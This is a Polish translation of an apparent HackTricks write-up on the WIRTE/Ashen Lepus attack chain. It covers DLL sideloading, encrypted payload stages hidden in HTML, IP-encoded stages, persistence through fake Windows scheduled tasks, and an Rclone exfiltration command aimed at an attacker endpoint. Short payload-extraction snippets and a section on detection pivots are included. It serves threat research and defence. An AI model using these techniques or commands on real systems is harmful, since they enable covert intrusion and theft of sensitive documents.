# <span class="translation-source-anchor" id="advanced-dll-side-loading-with-html-embedded-payload-staging"></span>Zaawansowany sideloading bibliotek DLL z etapowym dostarczaniem ładunku osadzonego w HTML

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tradecraft-overview"></span>Przegląd techniki działania

Ashen Lepus (znana również jako WIRTE) uzbroiła powtarzalny schemat łączący sideloading bibliotek DLL, etapowo dostarczane ładunki HTML i modularne backdoory .NET, aby utrzymywać dostęp do sieci dyplomatycznych na Bliskim Wschodzie. Z tej techniki może korzystać dowolny operator, ponieważ opiera się na:<sup>[[1]](#references)</sup>

- **Inżynieria społeczna z wykorzystaniem archiwów**: nieszkodliwe pliki PDF instruują ofiary, by pobrały archiwum RAR z serwisu do udostępniania plików. Archiwum zawiera wiarygodnie wyglądający plik EXE przeglądarki dokumentów, złośliwą bibliotekę DLL nazwaną jak zaufana biblioteka (np. `netutils.dll`, `srvcli.dll`, `dwampi.dll`, `wtsapi32.dll`) oraz plik-wabik `Document.pdf`.
- **Nadużycie kolejności wyszukiwania bibliotek DLL**: ofiara dwukrotnie klika plik EXE, system Windows rozwiązuje import biblioteki DLL, korzystając z bieżącego katalogu, a złośliwy loader (AshenLoader) uruchamia się w zaufanym procesie, podczas gdy otwiera się wabik w postaci pliku PDF, by nie wzbudzać podejrzeń.
- **Etapowe dostarczanie z użyciem narzędzi obecnych w systemie**: każdy kolejny etap (AshenStager → AshenOrchestrator → moduły) pozostaje poza dyskiem do chwili, gdy jest potrzebny; dostarcza się go w postaci zaszyfrowanych bloków ukrytych w pozornie nieszkodliwych odpowiedziach HTML.

## <span class="translation-source-anchor" id="multi-stage-side-loading-chain"></span>Wieloetapowy łańcuch sideloadingu

1. **Plik-wabik EXE → AshenLoader**: plik EXE ładuje bocznie AshenLoader, który przeprowadza rekonesans hosta, szyfruje zebrane informacje algorytmem AES-CTR i wysyła je metodą POST w rotacyjnie zmienianych parametrach, takich jak `token=`, `id=`, `q=` lub `auth=`, na ścieżki przypominające adresy API (np. `/api/v2/account`).<sup>[[1]](#references)</sup>
2. **Ekstrakcja z HTML**: serwer C2 ujawnia kolejny etap tylko wtedy, gdy geolokalizacja adresu IP klienta wskazuje region docelowy, a `User-Agent` odpowiada implantowi, co utrudnia działanie piaskownic. Jeśli kontrole przejdą pomyślnie, treść odpowiedzi HTTP zawiera blok `<headerp>...</headerp>` z ładunkiem AshenStager zaszyfrowanym za pomocą Base64/AES-CTR.
3. **Drugi sideloading**: AshenStager jest wdrażany wraz z kolejnym legalnym plikiem binarnym, który importuje `wtsapi32.dll`. Złośliwa kopia wstrzyknięta do pliku binarnego pobiera więcej kodu HTML, tym razem analizując `<article>...</article>` w celu odzyskania AshenOrchestrator.
4. **AshenOrchestrator**: modularny kontroler .NET, który dekoduje konfigurację JSON zakodowaną w Base64. Pola `tg` i `au` konfiguracji są łączone i haszowane, tworząc klucz AES, którym odszyfrowywane jest `xrk`. Otrzymane bajty służą jako klucz XOR dla każdego później pobieranego bloku modułu.
5. **Dostarczanie modułów**: każdy moduł jest opisany w komentarzach HTML, które przekierowują parser do dowolnego znacznika, omijając reguły statyczne szukające wyłącznie `<headerp>` lub `<article>`. Moduły obejmują mechanizmy trwałości (`PR*`), deinstalatory (`UN*`), rozpoznanie (`SN`), przechwytywanie ekranu (`SCT`) i eksplorację plików (`FE`).

### <span class="translation-source-anchor" id="html-container-parsing-pattern"></span>Schemat analizowania kontenera HTML

```csharp
var tag = Regex.Match(html, "<!--\s*TAG:\s*<(.*?)>\s*-->").Groups[1].Value;
var base64 = Regex.Match(html, $"<{tag}>(.*?)</{tag}>", RegexOptions.Singleline).Groups[1].Value;
var aesBytes = AesCtrDecrypt(Convert.FromBase64String(base64), key, nonce);
var module = XorBytes(aesBytes, xorKey);
LoadModule(JsonDocument.Parse(Encoding.UTF8.GetString(module)));
```

Nawet jeśli obrońcy zablokują lub usuną konkretny element, operator musi jedynie zmienić znacznik wskazany w komentarzu HTML, by wznowić dostarczanie.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-extraction-helper-python"></span>Pomocniczy skrypt do szybkiej ekstrakcji (Python)

```python
import base64, re, requests

html = requests.get(url, headers={"User-Agent": ua}).text
tag = re.search(r"<!--\s*TAG:\s*<(.*?)>\s*-->", html, re.I).group(1)
b64 = re.search(fr"<{tag}>(.*?)</{tag}>", html, re.S | re.I).group(1)
blob = base64.b64decode(b64)
# decrypt blob with AES-CTR, then XOR if required
```

## <span class="translation-source-anchor" id="html-staging-evasion-parallels"></span>Podobieństwa do technik omijania zabezpieczeń przez etapowanie w HTML

Najnowsze badania nad przemycaniem kodu HTML (Talos) opisują ładunki ukryte jako ciągi Base64 wewnątrz bloków `<script>` w załącznikach HTML, dekodowane w czasie działania za pomocą JavaScript.<sup>[[2]](#references)</sup> Tę samą sztuczkę można wykorzystać ponownie w odpowiedziach C2: umieszczać zaszyfrowane bloki w znaczniku script (lub innym elemencie DOM) i dekodować je w pamięci przed użyciem AES/XOR, dzięki czemu strona wygląda jak zwykły HTML. Talos opisuje również wielowarstwowe zaciemnianie (zmiana nazw identyfikatorów oraz Base64/Caesar/AES) wewnątrz znaczników script, co dobrze pasuje do bloków C2 etapowanych w HTML.<sup>[[2]](#references)</sup> Warto też wspomnieć o późniejszym raporcie Talos na temat **solenia ukrytego tekstu** : podział Base64 za pomocą nieistotnych komentarzy HTML lub białych znaków wystarczy, by zmylić proste ekstraktory oparte na wyrażeniach regularnych, a jednocześnie zachować trywialną rekonstrukcję po stronie przeglądarki.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="recent-variant-notes-2024-2025"></span>Uwagi dotyczące nowszych wariantów (2024–2025)

- Check Point zaobserwował w 2024 r. kampanie WIRTE, które nadal opierały się na sideloadingu z użyciem archiwów, ale jako pierwszy etap wykorzystywały `propsys.dll` (stagerx64). Stager dekoduje kolejny ładunek za pomocą Base64 + XOR (klucz `53`), wysyła żądania HTTP ze stałą wartością `User-Agent` i wydobywa zaszyfrowane bloki osadzone między znacznikami HTML. W jednej z gałęzi etap odtworzono z długiej listy osadzonych ciągów IP, zdekodowanych za pomocą `RtlIpv4StringToAddressA`, a następnie połączonych w bajty ładunku.<sup>[[3]](#references)</sup>
- OWN-CERT opisał wcześniej narzędzia WIRTE, w których dropper wykorzystujący side-loading `wtsapi32.dll` chronił ciągi za pomocą Base64 + TEA i używał samej nazwy DLL jako klucza deszyfrującego, a następnie zaciemniał dane identyfikujące hosta przez XOR/Base64 przed wysłaniem ich do C2.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="reconstructing-ip-encoded-stages"></span>Odtwarzanie etapów zakodowanych w adresach IP

Gałąź WIRTE z 2024 r. wykorzystująca `propsys.dll` pokazuje, że kolejny plik PE nie musi być przechowywany jako jeden ciągły blok HTML. Loader może przechowywać bajty etapu w postaci ciągów adresów IPv4 i odtwarzać je za pomocą `RtlIpv4StringToAddressA`, co jest ściśle związane z techniką **IPfuscation** stosowaną przez Hive.<sup>[[3]](#references)[[5]](#references)</sup> Z operacyjnego punktu widzenia jest to przydatne, gdy atakujący chce, aby strona HTML zawierała coś, co wygląda na nieszkodliwe IOC lub dane konfiguracyjne, zamiast oczywistego ładunku Base64.

```python
import pathlib, re, socket

text = pathlib.Path("stage.txt").read_text(encoding="utf-8")
ips = re.findall(r'((?:\d{1,3}\.){3}\d{1,3})', text)
blob = b"".join(socket.inet_aton(ip) for ip in ips)
pathlib.Path("stage.bin").write_bytes(blob)
```

Jeśli odzyskane bajty zaczynają się od `MZ`, prawdopodobnie udało się bezpośrednio odtworzyć kolejny plik PE. Jeśli nie, sprawdź, czy na początku nie ma warstwy XOR/Base64 albo krótkich fragmentów separatorów między adresami.

## <span class="translation-source-anchor" id="swappable-dll-names--host-rotation"></span>Wymienne nazwy DLL i rotacja hostów

Istotną zaletą tego schematu jest to, że **backend etapowania HTML/AES/XOR może pozostać niezmieniony, podczas gdy zmienia się tylko para używana do side-loadingu**. W różnych kampaniach WIRTE używało kolejno `netutils.dll`, `srvcli.dll`, `dwampi.dll`, `wtsapi32.dll` i `propsys.dll`, co jest przydatne, ponieważ:<sup>[[1]](#references)[[3]](#references)</sup>

- `propsys.dll` i `wtsapi32.dll` to mało wyróżniające się nazwy bibliotek DLL systemu Windows, których obecności obrońcy spodziewają się w `%System32%` / `%SysWOW64%`.
- Publiczne katalogi, takie jak **HijackLibs** , już zawierają mapowania wielu plików binarnych, które załadują biblioteki DLL o tych nazwach z katalogu skopiowanej aplikacji, zapewniając operatorom alternatywne hosty bez konieczności przeprojektowywania stagera.
- Dostosować trzeba jedynie zestaw eksportów do danego hosta. Parser HTML, procedury AES/XOR i loader modułów można zwykle przenieść bez zmian do biblioteki DLL pośredniczącej w przekazywaniu wywołań.

W przypadku prac w ofensywnym laboratorium oznacza to, że problem można podzielić na dwa zadania: **(1) znaleźć stabilny, podpisany host, który lokalnie wyszukuje wybraną nazwę DLL** oraz **(2) ponownie wykorzystać tę samą logikę loadera opartego na etapowanym HTML-u za tą biblioteką DLL**.

## <span class="translation-source-anchor" id="crypto--c2-hardening"></span>Zabezpieczenia kryptograficzne i C2

- **AES-CTR wszędzie**: obecne loadery osadzają klucze 256-bitowe oraz nonce’y (np. `{9a 20 51 98 ...}`) i opcjonalnie dodają warstwę XOR z użyciem ciągów takich jak `msasn1.dll`, przed deszyfrowaniem lub po nim.<sup>[[1]](#references)</sup>
- **Różne warianty materiału kluczowego**: wcześniejsze loadery chroniły osadzone ciągi za pomocą Base64 + TEA, a klucz deszyfrujący wyprowadzano z nazwy złośliwej biblioteki DLL (np. `wtsapi32.dll`).<sup>[[4]](#references)</sup>
- **Podział infrastruktury i maskowanie subdomen**: serwery etapujące są rozdzielone dla poszczególnych narzędzi, hostowane w różnych ASN-ach, a czasem udostępniane przez subdomeny wyglądające na legalne, dzięki czemu wykrycie jednego etapu nie ujawnia pozostałych.
- **Przemycanie danych z rozpoznania**: gromadzone dane obejmują teraz także wykazy Program Files, aby wykrywać aplikacje o dużej wartości, i są zawsze szyfrowane przed opuszczeniem hosta.
- **Rotacja URI**: parametry zapytań i ścieżki REST zmieniają się między kampaniami (`/api/v1/account?token=` → `/api/v2/account?auth=`), unieważniając kruche mechanizmy detekcji.
- **Przypinanie User-Agent i bezpieczne przekierowania**: infrastruktura C2 odpowiada wyłącznie na dokładnie określone ciągi UA, a w pozostałych przypadkach przekierowuje do nieszkodliwych serwisów informacyjnych lub zdrowotnych, aby nie rzucać się w oczy.
- **Kontrolowane dostarczanie**: serwery stosują geofencing i odpowiadają wyłącznie prawdziwym implantom. Nieautoryzowani klienci otrzymują niebudujący podejrzeń kod HTML.

## <span class="translation-source-anchor" id="persistence--execution-loop"></span>Mechanizm utrwalania i pętla wykonywania

AshenStager tworzy zaplanowane zadania podszywające się pod zadania konserwacyjne systemu Windows i uruchamiane za pośrednictwem `svchost.exe`, np.:<sup>[[1]](#references)</sup>

- `C:\Windows\System32\Tasks\Windows\WindowsDefenderUpdate\Windows Defender Updater`
- `C:\Windows\System32\Tasks\Windows\WindowsServicesUpdate\Windows Services Updater`
- `C:\Windows\System32\Tasks\Automatic Windows Update`

Te zadania ponownie uruchamiają łańcuch sideloadingu podczas rozruchu lub w regularnych odstępach czasu, dzięki czemu AshenOrchestrator może żądać nowych modułów bez ponownego zapisywania ich na dysku.

## <span class="translation-source-anchor" id="using-benign-sync-clients-for-exfiltration"></span>Wykorzystywanie legalnych klientów synchronizacji do eksfiltracji danych

Operatorzy umieszczają dokumenty dyplomatyczne w `C:\Users\Public` (lokalizacji dostępnej do odczytu dla wszystkich i niewzbudzającej podejrzeń) za pomocą dedykowanego modułu, a następnie pobierają legalny plik binarny [Rclone](https://rclone.org/), aby zsynchronizować ten katalog z zasobami atakującego. Unit42 odnotowuje, że to pierwszy zaobserwowany przypadek użycia Rclone do eksfiltracji danych przez tego aktora, co wpisuje się w szerszy trend nadużywania legalnych narzędzi synchronizacji, by wtapiać się w normalny ruch:<sup>[[1]](#references)</sup>

1. **Przygotowanie**: skopiuj/zbierz pliki docelowe w `C:\Users\Public\{campaign}\`.
2. **Konfiguracja**: dostarcz konfigurację Rclone wskazującą punkt końcowy HTTPS kontrolowany przez atakującego (np. `api.technology-system[.]com`).
3. **Synchronizacja**: uruchom `rclone sync "C:\Users\Public\campaign" remote:ingest --transfers 4 --bwlimit 4M --quiet`, aby ruch przypominał zwykłe kopie zapasowe w chmurze.

Ponieważ Rclone jest powszechnie używany do legalnych kopii zapasowych, obrońcy muszą zwracać uwagę na nietypowe uruchomienia (nowe pliki binarne, podejrzane lokalizacje zdalne lub nagłe synchronizowanie zawartości `C:\Users\Public`).

## <span class="translation-source-anchor" id="detection-pivots"></span>Wskazówki dotyczące wykrywania

- Generuj alerty dla **podpisanych procesów** , które nieoczekiwanie ładują biblioteki DLL ze ścieżek zapisywalnych przez użytkowników (filtry Procmon + `Get-ProcessMitigation -Module`), zwłaszcza gdy nazwy bibliotek DLL pokrywają się z `netutils`, `srvcli`, `dwampi`, `wtsapi32` lub `propsys`.<sup>[[6]](#references)</sup>
- Sprawdzaj podejrzane odpowiedzi HTTPS pod kątem **dużych ciągów Base64 osadzonych w nietypowych znacznikach** lub ukrytych w komentarzach `<!-- TAG: <xyz> -->`.
- Najpierw normalizuj HTML: **usuwaj komentarze i redukuj wielokrotne białe znaki przed wyodrębnieniem Base64**, ponieważ technika unikania wykrycia polegająca na ukrywaniu tekstu w komentarzach może rozdzielać ładunki.
- Rozszerz analizę HTML o **ciągi Base64 w blokach `<script>`** (przygotowanie w stylu przemycania HTML), które są dekodowane przez JavaScript przed przetwarzaniem AES/XOR.
- Szukaj powtarzających się wywołań **`RtlIpv4StringToAddressA`, po których następuje składanie bufora**, zwłaszcza gdy otaczające je ciągi to długie listy adresów IPv4, a nie rzeczywiste cele sieciowe.
- Szukaj **zaplanowanych zadań** , które uruchamiają `svchost.exe` z argumentami niepowiązanymi z usługami lub wskazują z powrotem na katalogi dropperów.
- Śledź **przekierowania C2** , które zwracają ładunki wyłącznie dla dokładnie dopasowanych ciągów `User-Agent`, a w pozostałych przypadkach przekierowują do legalnych domen z wiadomościami lub informacjami o zdrowiu.
- Monitoruj pojawianie się plików binarnych **Rclone** poza lokalizacjami zarządzanymi przez dział IT, nowych plików `rclone.conf` lub zadań synchronizacji pobierających dane z katalogów przejściowych, takich jak `C:\Users\Public`.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Powiązany z Hamasem Ashen Lepus atakuje podmioty dyplomatyczne na Bliskim Wschodzie za pomocą nowego zestawu złośliwego oprogramowania AshTag](https://unit42.paloaltonetworks.com/hamas-affiliate-ashen-lepus-uses-new-malware-suite-ashtag/)
- [2] [Ukryte między znacznikami: wgląd w techniki unikania wykrycia w przemycaniu HTML](https://blog.talosintelligence.com/hidden-between-the-tags-insights-into-evasion-techniques-in-html-smuggling/)
- [3] [Powiązany z Hamasem aktor zagrażający, WIRTE, kontynuuje działania na Bliskim Wschodzie i przechodzi do działań destrukcyjnych](https://research.checkpoint.com/2024/hamas-affiliated-threat-actor-expands-to-disruptive-activity/)
- [4] [WIRTE: w poszukiwaniu straconego czasu](https://www.own.security/en/ressources/blog/wirte-analyse-campagne-cyber-own-cert)
- [5] [Ransomware Hive wykorzystuje nowatorską technikę IPfuscation, aby uniknąć wykrycia](https://www.sentinelone.com/blog/hive-ransomware-deploys-novel-ipfuscation-technique/)
- [6] [Możliwe sideloadowanie systemowej biblioteki DLL z lokalizacji innych niż systemowe](https://detection.fyi/sigmahq/sigma/windows/image_load/image_load_side_load_from_non_system_location/)
- [7] [Dodawanie ukrytych ciągów tekstowych do wiadomości e-mail w celu zmylenia mechanizmów wykrywania](https://blog.talosintelligence.com/seasoning-email-threats-with-hidden-text-salting/)

{{#include ../../../banners/hacktricks-training.md}}
